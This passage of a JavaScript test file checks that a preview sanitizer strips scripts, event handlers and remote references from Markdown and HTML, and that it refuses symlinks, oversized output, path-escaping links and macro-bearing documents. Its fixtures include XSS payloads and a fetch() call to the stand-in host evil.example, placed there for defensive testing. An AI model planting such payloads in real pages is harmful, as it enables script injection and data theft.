  const dir = await workspace(t);
  const md = `# Report\n\n<script>alert(1)</script>\n\n[link](${linked('lab', '/srv/report.pdf')})\n[bad](https://evil.example/)\n`;
  await write(dir, 'report.md', md);
  const file = join(dir, 'report.md');
  await preparePreviewFile(file, classifyPreview('/srv/report.md'), PORT);
  const text = (await read(dir, 'report.md')).toString('utf8');
  assert.doesNotMatch(text, /<script|evil\.example/iu);
  assert.match(text, /127\.0\.0\.1:45877/);
  assert.ok((await read(dir, 'report.md')).length <= 2 * MiB);

  const htmlFile = join(dir, 'page.html');
  await write(dir, 'page.html', '<body><script>alert(1)</script><p>ok</p></body>');
  await preparePreviewFile(htmlFile, classifyPreview('/srv/page.html'), PORT);
  const page = (await read(dir, 'page.html')).toString('utf8');
  assert.doesNotMatch(page, /<script/iu);
  assert.match(page, /Content-Security-Policy/u);
  assert.match(page, /<p>ok<\/p>/u);
  // The atomic replace must not leave a temporary sibling behind.
  const neighbours = await readdir(dir);
  assert.deepEqual(neighbours.filter(name => name.includes('dsh-preview')), []);
  assert.deepEqual(neighbours.sort(), ['page.html', 'report.md']);
});

test('preparePreviewFile rejects mismatched extensions, bad ports, directories and missing files', async t => {
  const dir = await workspace(t);
  await write(dir, 'page.md', '# x\n');
  await rejects(() => preparePreviewFile(join(dir, 'page.md'), { kind: 'html', ext: '.html' }, PORT), 'invalid');
  await rejects(() => preparePreviewFile(join(dir, 'page.md'), { kind: 'html' }, PORT), 'invalid');
  await rejects(() => preparePreviewFile(join(dir, 'page.md'), 'markdown', 80), 'invalid');
  await rejects(() => preparePreviewFile(join(dir, 'page.md'), 'nope', PORT), 'invalid');
  await rejects(() => preparePreviewFile(join(dir, 'page.md'), null, PORT), 'invalid');
  await mkdir(join(dir, 'folder.md'));
  await rejects(() => preparePreviewFile(join(dir, 'folder.md'), 'markdown', PORT), 'invalid');
  await rejects(() => preparePreviewFile(join(dir, 'absent.md'), 'markdown', PORT), 'not_found');
  // Accepting a bare kind string works too.
  await preparePreviewFile(join(dir, 'page.md'), 'markdown', PORT);
  assert.match((await read(dir, 'page.md')).toString('utf8'), /^# x$/mu);
});

test('a symlinked staged file is refused instead of followed', async t => {
  const dir = await workspace(t);
  const outside = await mkdtemp(join(tmpdir(), 'dsh-preview-outside-'));
  t.after(() => rm(outside, { recursive: true, force: true }));
  await writeFile(join(outside, 'secret.md'), '# secret\n');
  const link = join(dir, 'link.md');
  let made = 'symlink';
  try {
    await symlink(join(outside, 'secret.md'), link);
  } catch {
    // Windows needs a privilege for symlinks; a directory junction needs none and
    // exercises the same reparse-point path (lstat reports it as a symlink).
    try {
      execFileSync('cmd', ['/c', 'mklink', '/J', link, outside], { stdio: 'ignore' });
      made = 'junction';
    } catch (error) {
      t.skip('no reparse point can be created here: ' + error.code);
      return;
    }
  }
  assert.ok((await lstat(link)).isSymbolicLink(), made);
  await rejects(() => preparePreviewFile(link, 'markdown', PORT), 'invalid');
  // The link target must be untouched.
  assert.equal((await readFile(join(outside, 'secret.md'), 'utf8')), '# secret\n');
});

test('sanitized output that outgrows the byte cap is refused, not written', async t => {
  const dir = await workspace(t);
  const file = join(dir, 'wide.html');
  // Escaping & to &amp; multiplies the length past 2 MiB after sanitizing.
  await writeFile(file, '<p>' + '&'.repeat(700_000) + '</p>');
  const before = (await stat(file)).size;
  await rejects(() => preparePreviewFile(file, 'html', PORT), 'too_large');
  assert.equal((await stat(file)).size, before);
});

test('file mode survives an in-place rewrite', async t => {
  const dir = await workspace(t);
  for (const [name, body, format] of [
    ['a.md', '# a\n', 'markdown'],
    ['b.html', '<p>a</p>', 'html'],
    ['c.txt', 'a\n', 'text'],
  ]) {
    const file = join(dir, name);
    await writeFile(file, body, { mode: 0o640 });
    const before = (await stat(file)).mode & 0o777;
    await preparePreviewFile(file, format, PORT);
    assert.equal((await stat(file)).mode & 0o777, before, name);
  }
});

test('empty files: text passes, binary formats are refused', async t => {
  const dir = await workspace(t);
  await write(dir, 'empty.txt', '');
  await preparePreviewFile(join(dir, 'empty.txt'), 'text', PORT);
  for (const name of ['empty.png', 'empty.pdf', 'empty.docx']) {
    await write(dir, name, '');
    await rejects(() => preparePreviewFile(join(dir, name), classifyPreview('/x/' + name), PORT), 'binary');
  }
});

test('richViewerActive preserves rich Markdown features while still sanitizing remote HTML strictly', async t => {
  const dir = await workspace(t);
  const richMd = [
    '---',
    'title: Architecture Deck',
    'theme: minimalist',
    '---',
    '',
    '# Diagram & Slides',
    '',
    'See https://example.com/docs and [Spec](./spec.pdf) and [Root](../README.md) and [Escape](../../etc/passwd).',
    '',
    '```mermaid',
    'flowchart LR',
    '  A --> B',
    '```',
    '',
    '<!-- slide -->',
    '',
    'Slide two body.',
    '',
  ].join('\n');
  const mdFile = join(dir, 'deck.md');
  await writeFile(mdFile, richMd, 'utf8');
  await preparePreviewFile(mdFile, classifyPreview('/srv/work/docs/deck.md'), PORT, {
    richViewerActive: true,
    remoteTarget: { alias: 'lab', root: '/srv/work', path: '/srv/work/docs/deck.md' },
  });
  const outMd = await readFile(mdFile, 'utf8');
  assert.match(outMd, /^---\ntitle: Architecture Deck\ntheme: minimalist\n---/);
  assert.match(outMd, /```mermaid\nflowchart LR\n  A --> B\n```/);
  assert.match(outMd, /<!-- slide -->/);
  assert.ok(!outMd.includes('\u200B'), 'must not inject zero-width spaces in richViewerActive mode');
  assert.ok(outMd.includes('https://example.com/docs'));
  assert.ok(outMd.includes(`[Spec](${linked('lab', '/srv/work/docs/spec.pdf')})`));
  assert.ok(outMd.includes(`[Root](${linked('lab', '/srv/work/README.md')})`));
  assert.ok(outMd.includes('[Escape](../../etc/passwd)'), 'out-of-root relative link must not be authorized');

  // NUL and control bytes are still rejected in richViewerActive Markdown.
  await writeFile(join(dir, 'ctrl.md'), 'bad\x07control\n', 'utf8');
  await rejects(() => preparePreviewFile(join(dir, 'ctrl.md'), 'markdown', PORT, { richViewerActive: true }), 'binary');

  // Remote HTML MUST ALWAYS be sanitized even when richViewerActive is true (blocking arbitrary script execution).
  const richHtml = '<!doctype html><html><head><style>body{background:url(https://evil.example/a)}</style></head><body onload="alert(1)"><p>Safe body</p><svg><script>alert(2)</script></svg><canvas id="c"></canvas><script>fetch("https://evil.example")</script></body></html>';
  const htmlFile = join(dir, 'app.html');
  await writeFile(htmlFile, richHtml, 'utf8');
  await preparePreviewFile(htmlFile, classifyPreview('/srv/work/app.html'), PORT, { richViewerActive: true });
  const sanitizedHtml = await readFile(htmlFile, 'utf8');
  assert.doesNotMatch(sanitizedHtml, /<\s*script/iu);
  assert.doesNotMatch(sanitizedHtml, /<\s*svg/iu);
  assert.doesNotMatch(sanitizedHtml, /<\s*canvas/iu);
  assert.doesNotMatch(sanitizedHtml, /onload|evil\.example|fetch\(/iu);
  assert.match(sanitizedHtml, /<p>Safe body<\/p>/u);
  assert.ok(cspOf(sanitizedHtml).includes("script-src 'none'"));

  await writeFile(join(dir, 'bad.html'), Buffer.from([0x3c, 0xff, 0xfe]));
  await rejects(() => preparePreviewFile(join(dir, 'bad.html'), 'html', PORT, { richViewerActive: true }), 'binary');

  // Binary format verifiers stay enforced in richViewerActive mode.
  await write(dir, 'fake-rich.png', Buffer.from('not a png', 'utf8'));
  await rejects(() => preparePreviewFile(join(dir, 'fake-rich.png'), classifyPreview('/x/fake-rich.png'), PORT, { richViewerActive: true }), 'binary');
  const macro = await ooxml(dir, 'macro-rich.docx', docxEntries([{ name: 'word/vbaProject.bin', data: Buffer.alloc(32) }]));
  await rejects(() => preparePreviewFile(macro, classifyPreview('/x/macro-rich.docx'), PORT, { richViewerActive: true }), 'unsupported');
});
